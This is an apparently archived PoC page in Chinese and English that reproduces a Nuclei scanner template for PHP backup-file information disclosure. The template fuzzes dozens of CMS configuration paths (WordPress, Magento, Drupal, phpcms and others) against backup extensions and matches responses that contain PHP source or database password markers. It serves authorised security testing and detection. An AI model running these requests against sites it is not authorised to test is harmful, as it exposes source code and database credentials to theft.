---
title: 'php-backup-files: PHP Source - Backup File Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: PHP Source
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/php-backup-files.yaml
biupoc_url: https://poc.biu.life/ti/8hHTSflle8UYOnJxua19ZyUtdQyMAB7Pnf94ZIvjMynu-SDQMSmhqpaKqAr6dzhJrT5D_A6rX-dN8hE6aHnOJTV2CfnFR7ZBdb1j_Ib_NCKE8otn
references:
- https://medium.com/@AhmadSopyan/information-disclosure-part-3-source-code-disclosure-via-backup-files-ce26138745c7
- https://www.exploit-db.com/exploits/24384
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/04-Review_Old_Backup_and_Unreferenced_Files_for_Sensitive_Information
- https://www.acunetix.com/vulnerabilities/web/configuration-file-source-code-disclosure/
- https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-via-backup-files
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/generic-php-files.yaml
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/source-code-disclosure-php
- https://www.acunetix.com/blog/web-security-zone/how-to-stop-backup-leaking-sensitive-information/
- https://www.blue-bag.com/blog/exploiting-backup-copies-settings
- https://infosecwriteups.com/portswigger-academy-lab-source-code-disclosure-via-backup-files-5f5e6ad3db30
---

# php-backup-files: PHP Source - Backup File Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8hHTSflle8UYOnJxua19ZyUtdQyMAB7Pnf94ZIvjMynu-SDQMSmhqpaKqAr6dzhJrT5D_A6rX-dN8hE6aHnOJTV2CfnFR7ZBdb1j_Ib_NCKE8otn) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：PHP Source
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PHP Source File is disclosed to external users.

## PoC

```yaml
id: php-backup-files

info:
  name: PHP Source - Backup File Information Disclosure
  author: StreetOfHackerR007,pwnhxl,mastercho,0xpugal
  severity: medium
  description: PHP Source File is disclosed to external users.
  metadata:
    max-request: 1512
  tags: exposure,backup,php,disclosure,fuzz,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{filepath}}{{bakext}}"

    attack: clusterbomb
    payloads:
      filepath:
        - /wp-config.php # wordpress
        - /wp-config # wordpress
        - /site/default/settings.php # drupal
        - /installation/configuration.php # joomla
        - /app/etc/env.php # magento 2
        - /app/etc/local.xml # magento 1
        - /Application/Common/Conf/config.php # thinkphp
        - /environments/dev/common/config/main-local.php # yii
        - /environments/prod/common/config/main-local.php # yii
        - /common/config/main-local.php # yii
        - /system/config/default.php # opencart
        - /typo3conf/localconf.php # typo3
        - /config/config_global.php # discuz
        - /config/config_ucenter.php # discuz
        - /textpattern/config.php # textpattern
        - /data/common.inc.php # dedecms
        - /caches/configs/database.php # phpcms
        - /caches/configs/system.php # phpcms
        - /include/config.inc.php # phpcms
        - /include/config.php # xbtit
        - /includes/config.php # vbulletin
        - /includes/config # vbulletin
        - /phpsso_server/caches/configs/database.php # phpcms
        - /phpsso_server/caches/configs/system.php # phpcms
        - /zb_users/c_option.php # zblog
        - /e/class/config.php # empirecms
        - /e/config/config.php # empirecms
        - /data/sql_config.php # phpwind
        - /data/bbscache/config.php # phpwind
        - /app/config/parameters.yml # prestashop 1.7,1.8
        - /app/config/parameters.php # prestashop 1.7,1.8
        - /config/settings.inc.php # prestashop  > 1.5,1.6
        - /config/settings.old.php # prestashop  > 1.5,1.6
        - /manager/includes/config.inc.php # MODX CMS
        - /app/config/parameters.ini # Symfony
        - /phinx.yml # CS-Cart
        - /db.php
        - /conn.php
        - /database.php
        - /db_config.php
        - /config.inc.php
        - /data/config.php
        - /config/config.php
        - /index.php
        - /default.php
        - /main.php
        - /settings.php
        - /header.php
        - /footer.php
        - /login.php
        - /404.php
        - /wp-login.php
        - /config.php
        - /config
        - /const.DB.php.bak
        - /const.DB.php

      bakext:
        - ".~"
        - ".bk"
        - ".bak"
        - ".bkp"
        - ".BAK"
        - ".blank"
        - ".swp"
        - ".swo"
        - ".swn"
        - ".tmp"
        - ".save"
        - ".old"
        - ".new"
        - ".orig"
        - ".rej"
        - ".dist"
        - ".eski"  # Turkish word for .bak its common on file backups
        - ".txt"
        - ".disabled"
        - ".original"
        - ".backup"
        - "_bak"
        - "_1.bak"
        - "~"
        - "!"
        - ".0"
        - ".1"
        - ".2"
        - ".3"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - "<?php"
          - "<?="
        condition: or

      - type: word
        part: body
        words:
          - "?>"
          - "($"
          - "$_GET["
          - "$_POST["
          - "$_REQUEST["
          - "$_SERVER["
          - "'DB_PASSWORD'"
          - "'DBPASS'"
          - "'dbname'"
          - "'database_name'"
          - "database_type"
          - "_DB_NAME_"
          - "define('DB"
          - "environments:"
        condition: or

      - type: word
        part: header
        words:
          - "text/plain"
          - "bytes"
        condition: or
# digest: 4a0a00473045022100e6805b377674e29befb9797324039427a8de1ab886ea30fc90a78d3a49569cd8022027be33580dffe7f3587b816fe4babd4674c26538d3c132a5c482fe6d7497efcc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_php-backup-files-php-source-backup-file-information-disclosure.yaml`](../../pocs/2025/2025_php-backup-files-php-source-backup-file-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/php-backup-files.yaml
- https://medium.com/@AhmadSopyan/information-disclosure-part-3-source-code-disclosure-via-backup-files-ce26138745c7
- https://www.exploit-db.com/exploits/24384
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/04-Review_Old_Backup_and_Unreferenced_Files_for_Sensitive_Information
- https://www.acunetix.com/vulnerabilities/web/configuration-file-source-code-disclosure/
- https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-via-backup-files
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/generic-php-files.yaml
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/source-code-disclosure-php
- https://www.acunetix.com/blog/web-security-zone/how-to-stop-backup-leaking-sensitive-information/
- https://www.blue-bag.com/blog/exploiting-backup-copies-settings
- https://infosecwriteups.com/portswigger-academy-lab-source-code-disclosure-via-backup-files-5f5e6ad3db30
